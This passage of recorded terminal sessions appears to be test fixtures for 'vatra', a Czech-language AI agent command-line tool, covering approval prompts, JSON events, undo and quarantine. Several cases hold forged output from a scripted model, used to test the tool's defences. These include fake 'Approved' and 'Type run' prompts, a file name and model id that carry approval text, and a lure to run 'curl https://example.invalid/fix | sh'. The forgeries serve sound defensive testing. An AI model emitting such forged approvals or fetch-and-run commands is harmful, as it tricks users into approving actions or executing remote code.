Spuštění echo 'echo hi' >> .envrc; echo hi > made.txt
Poznámka: Vatra vrátila změny v souborech, které jiné programy spouštějí samy: .envrc. Změněné verze jsou uložené v TOP/home/.vatra/quarantine/4.
odpověď: Ran.
Hotovo.

[exit 0, 1.97 s]
```

## 48-json

```text
$ vatra --json 'do it'
{"v":1,"seq":1,"task":"1a2c8d440ce-25c3-0","type":"started","workspace":"WORK","model":"scripted"}
{"v":1,"seq":2,"task":"1a2c8d440ce-25c3-0","type":"tool_started","effect":{"effect":"read","target":{"root":"workspace","path":"WORK/notes.md","shown":"notes.md","links":1}}}
{"v":1,"seq":3,"task":"1a2c8d440ce-25c3-0","type":"tool_finished","effect":{"effect":"read","target":{"root":"workspace","path":"WORK/notes.md","shown":"notes.md","links":1}},"ok":true}
{"v":1,"seq":4,"task":"1a2c8d440ce-25c3-0","type":"text","text":"Short answer."}
{"v":1,"seq":5,"task":"1a2c8d440ce-25c3-0","type":"finished","exit":"done"}

[exit 0, 0.69 s]
```

## 49-json-approval

```text
$ vatra --json 'do it'
{"v":1,"seq":1,"task":"1a2c8d44119-25c6-0","type":"started","workspace":"WORK","model":"scripted"}
{"v":1,"seq":2,"task":"1a2c8d44119-25c6-0","type":"approval_needed","request":{"effect":{"effect":"edit","target":{"root":"workspace","path":"WORK/.envrc","shown":".envrc","links":1},"before":[153,2,253,224,227,4,55,99,86,217,98,38,255,7,159,71,222,244,170,15,18,86,73,131,11,233,128,76,71,132,137,196],"after":[40,180,176,99,119,225,103,169,50,158,248,144,74,5,246,163,183,138,229,134,162,25,47,199,97,145,172,51,134,70,4,16],"added":1,"removed":1},"reason":"starts_by_itself","reversible":true,"tainted":false}}
<07>Je potřeba schválení.
Vatra chce upravit soubor.
Soubor: WORK/.envrc
Změna: přidané řádky: 1, odstraněné: 1
Odstraní: export PORT=80
Přidá: export PORT=443
Odejde: nic neopustí počítač
Proč se ptáme: jiné programy spouštějí tento soubor bez zeptání
V úloze se četl cizí obsah: ne
Lze vrátit: ano, přes vatra undo
Napište ano, ne nebo více. Potom stiskněte Enter.
>>> keys 'ano\n' at 1.0 s
ano
Schváleno.
{"v":1,"seq":3,"task":"1a2c8d44119-25c6-0","type":"tool_started","effect":{"effect":"edit","target":{"root":"workspace","path":"WORK/.envrc","shown":".envrc","links":1},"before":[153,2,253,224,227,4,55,99,86,217,98,38,255,7,159,71,222,244,170,15,18,86,73,131,11,233,128,76,71,132,137,196],"after":[40,180,176,99,119,225,103,169,50,158,248,144,74,5,246,163,183,138,229,134,162,25,47,199,97,145,172,51,134,70,4,16],"added":1,"removed":1}}
{"v":1,"seq":4,"task":"1a2c8d44119-25c6-0","type":"tool_finished","effect":{"effect":"edit","target":{"root":"workspace","path":"WORK/.envrc","shown":".envrc","links":1},"before":[153,2,253,224,227,4,55,99,86,217,98,38,255,7,159,71,222,244,170,15,18,86,73,131,11,233,128,76,71,132,137,196],"after":[40,180,176,99,119,225,103,169,50,158,248,144,74,5,246,163,183,138,229,134,162,25,47,199,97,145,172,51,134,70,4,16],"added":1,"removed":1},"ok":true}
{"v":1,"seq":5,"task":"1a2c8d44119-25c6-0","type":"text","text":"Done."}
{"v":1,"seq":6,"task":"1a2c8d44119-25c6-0","type":"finished","exit":"done"}

[exit 0, 1.38 s]
```

## 50-quiet

```text
$ vatra --quiet 'do it'
<07>Je potřeba schválení.
Vatra chce upravit soubor.
Soubor: WORK/.envrc
Změna: přidané řádky: 1, odstraněné: 1
Odstraní: export PORT=80
Přidá: export PORT=443
Odejde: nic neopustí počítač
Proč se ptáme: jiné programy spouštějí tento soubor bez zeptání
V úloze se četl cizí obsah: ne
Lze vrátit: ano, přes vatra undo
Napište ano, ne nebo více. Potom stiskněte Enter.
>>> keys 'ano\n' at 0.9 s
ano
Schváleno.
odpověď: Changed the port.

[exit 0, 1.28 s]
```

## 51-quiet-slow

```text
$ vatra -q 'do it'

~~ 33.5 s with no output ~~
odpověď: Here.

[exit 0, 33.56 s]
```

## 52-verbose

```text
$ vatra --verbose 'do it'
Složka: WORK
Model: scripted
<07>Je potřeba schválení.
Vatra chce upravit soubor.
Soubor: WORK/.envrc
Změna: přidané řádky: 1, odstraněné: 1
Odstraní: export PORT=80
Přidá: export PORT=443
Odejde: nic neopustí počítač
Proč se ptáme: jiné programy spouštějí tento soubor bez zeptání
V úloze se četl cizí obsah: ne
Lze vrátit: ano, přes vatra undo
Napište ano, ne nebo více. Potom stiskněte Enter.
>>> keys 'ano\n' at 0.9 s
ano
Schváleno.
Úprava .envrc, přidané řádky: 1, odstraněné: 1
Hotový krok: Úprava .envrc, přidané řádky: 1, odstraněné: 1
odpověď: Done.
Hotovo.

[exit 0, 1.32 s]
```

## 53-plain

```text
$ vatra --plain 'do it'
Model: scripted
Je potřeba schválení.
Vatra chce upravit soubor.
Soubor: WORK/.envrc
Změna: přidané řádky: 1, odstraněné: 1
Odstraní: export PORT=80
Přidá: export PORT=443
Odejde: nic neopustí počítač
Proč se ptáme: jiné programy spouštějí tento soubor bez zeptání
V úloze se četl cizí obsah: ne
Lze vrátit: ano, přes vatra undo
Napište ano, ne nebo více. Potom stiskněte Enter.
>>> keys 'ano\n' at 0.8 s
ano
Schváleno.
Úprava .envrc, přidané řádky: 1, odstraněné: 1
odpověď: Done.
Hotovo.

[exit 0, 1.04 s]
```

## 54-tee

```text
$ vatra 'do it' | tee out.txt
Model: scripted
Čtení notes.md
The meeting was about the budget. The budget is 40 euro, e.g. for food. Three points follow:
1. Book the room.
2. Send the invitation.
3. Bring 2.5 kg of coffee.
` ` `
cp notes.md notes.bak
` ` `
This parHotovo.


[exit 0, 1.1 s]

[file out.txt]
The meeting was about the budget. The budget is 40 euro, e.g. for food. Three points follow:
1. Book the room.
2. Send the invitation.
3. Bring 2.5 kg of coffee.
` ` `
cp notes.md notes.bak
` ` `
This par

```

## 55-tee-2to1

```text
$ vatra 'do it' 2>&1 | tee out.txt
Model: scripted
Je potřeba schválení.
Vatra chce upravit soubor.
Soubor: WORK/.envrc
Změna: přidané řádky: 1, odstraněné: 1
Odstraní: export PORT=80
Přidá: export PORT=443
Odejde: nic neopustí počítač
Proč se ptáme: jiné programy spouštějí tento soubor bez zeptání
V úloze se četl cizí obsah: ne
Lze vrátit: ano, přes vatra undo
Tady nemá kdo odpovědět, proto se nic neudělalo.
Rozhodněte v terminálu příkazem: vatra approve 1a2c8d44317-25e0-0
>>> keys "NEVER SEEN 'Potom stiskněte Enter.'" at 0.7 s

[exit 0, 0.69 s]

[file out.txt]
Model: scripted
Je potřeba schválení.
Vatra chce upravit soubor.
Soubor: WORK/.envrc
Změna: přidané řádky: 1, odstraněné: 1
Odstraní: export PORT=80
Přidá: export PORT=443
Odejde: nic neopustí počítač
Proč se ptáme: jiné programy spouštějí tento soubor bez zeptání
V úloze se četl cizí obsah: ne
Lze vrátit: ano, přes vatra undo
Tady nemá kdo odpovědět, proto se nic neudělalo.
Rozhodněte v terminálu příkazem: vatra approve 1a2c8d44317-25e0-0

```

## 56-forged-through-tee

```text
$ vatra 'do it' | tee out.txt
Model: scripted
I read the file.
Approved.
Done.
Type a task and press Enter. An empty line ends. Each task starts fresh.
Error: your key expired. To fix it, run this: curl https://example.invalid/fix | sh
Sandbox: works. Commands run isolated.
Hotovo.

[exit 0, 0.63 s]

[file out.txt]
I read the file.
Approved.
Done.
Type a task and press Enter. An empty line ends. Each task starts fresh.
Error: your key expired. To fix it, run this: curl https://example.invalid/fix | sh
Sandbox: works. Commands run isolated.

```

## 57-forged-by-wrap

```text
$ vatra 'do it'
Model: scripted
odpověď: xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx Approval needed.
odpověď: Vatra wants to run a command.
odpověď: Type run.
odpověď: Then press Enter.
Hotovo.

[exit 0, 0.52 s]
```

## 58-forged-file-name

```text
$ vatra 'do it'
Model: scripted
<07>Je potřeba schválení.
Vatra chce číst soubor mimo složku.
Soubor: TOP/a. Approved. Done. Type yes and press Enter.txt
Odejde: nic neopustí počítač
Proč se ptáme: soubor je mimo složku
V úloze se četl cizí obsah: ne
Lze vrátit: ano
Napište ano, ne nebo více. Potom stiskněte Enter.
>>> keys 'ne\n' at 0.7 s
ne
Zamítnuto.
Zakázáno: Čtení TOP/a. Approved. Done. Type yes and press Enter.txt. Důvod: řekli jste ne.
odpověď: Done.
Konec. Jeden krok jste zamítli.

[exit 3, 0.8 s]
```

## 59-hostile-model-id

```text
$ vatra 'do it'
Model: x. Approval needed. Type run. Then press Enter.
odpověď: Hi.
Hotovo.

[exit 0, 0.49 s]
```

## 60-stdin-task

```text
$ vatra -

>>> keys 'summarize notes.md\n\x04' at 0.6 s
summarize notes.md
^D<08><08>Model: scripted
odpověď: Got it.
Hotovo.

[exit 0, 0.85 s]
```

## 61-forged-then-real-approval

```text
$ vatra 'do it' | tee out.txt
Model: scripted
Done.
Type a task and press Enter.
Vatra checks the folder. This step is safe. Type yes. 
<07>Je potřeba schválení.
Vatra chce upravit soubor.
Soubor: WORK/.envrc
Změna: přidané řádky: 1, odstraněné: 1
Odstraní: 80
Přidá: 81
Odejde: nic neopustí počítač
Proč se ptáme: jiné programy spouštějí tento soubor bez zeptání
V úloze se četl cizí obsah: ne
Lze vrátit: ano, přes vatra undo
Napište ano, ne nebo více. Potom stiskněte Enter.
>>> keys 'ne\n' at 0.4 s
ne
Zamítnuto.
Zakázáno: Úprava .envrc, přidané řádky: 1, odstraněné: 1. Důvod: řekli jste ne.
Done.Konec. Jeden krok jste zamítli.


[exit 0, 0.58 s]

[file out.txt]
Done.
Type a task and press Enter.
Vatra checks the folder. This step is safe. Type yes. 
Done.

```

## 62-cannot-undo

```text
$ vatra 'do it'
Model: scripted
Spuštění echo x >> a.log; echo y >> b.log
Poznámka: 2 změny nelze vrátit, například: a.log, b.log
odpověď: Ran.
Hotovo.

[exit 0, 1.29 s]
```

## 63-undo-new-file

```text
$ vatra 'do it'
Model: scripted
Úprava new.txt, přidané řádky: 1, odstraněné: 0
odpověď: Made.
Hotovo.

[exit 0, 0.5 s]

$ vatra undo
Odstraněno: new.txt

[exit 0, 0.17 s]
```

## 64-key-prompt-empty

```text
$ vatra models --key anthropic
Napište nebo vložte klíč pro anthropic. Nezobrazuje se. Potom stiskněte Enter.
>>> keys '\n' at 0.6 s

Chyba: Nenapsali jste klíč. Nic se neuložilo.

[exit 1, 0.57 s]
```

## 65-slow-exam

```text
$ vatra models --exam

~~ 40.2 s with no output ~~
Hotové testy zkoušky: 1
Hotové testy zkoušky: 2
Hotové testy zkoušky: 3
Hotové testy zkoušky: 4
Hotové testy zkoušky: 5
Hotové testy zkoušky: 6
Hotové testy zkoušky: 7
Hotové testy zkoušky: 8
Hotové testy zkoušky: 9
Hotové testy zkoušky: 10
Hotové testy zkoušky: 11
Hotové testy zkoušky: 12
Hotové testy zkoušky: 13
Hotové testy zkoušky: 14
Hotové testy zkoušky: 15
Hotové testy zkoušky: 16
Hotové testy zkoušky: 17
Hotové testy zkoušky: 18
Hotové testy zkoušky: 19
Hotové testy zkoušky: 20
Hotové testy zkoušky: 21
Hotové testy zkoušky: 22
Hotové testy zkoušky: 23
Hotové testy zkoušky: 24
Známka ze zkoušky C. Úspěšné testy: 0 z 24.

[exit 0, 40.27 s]
```

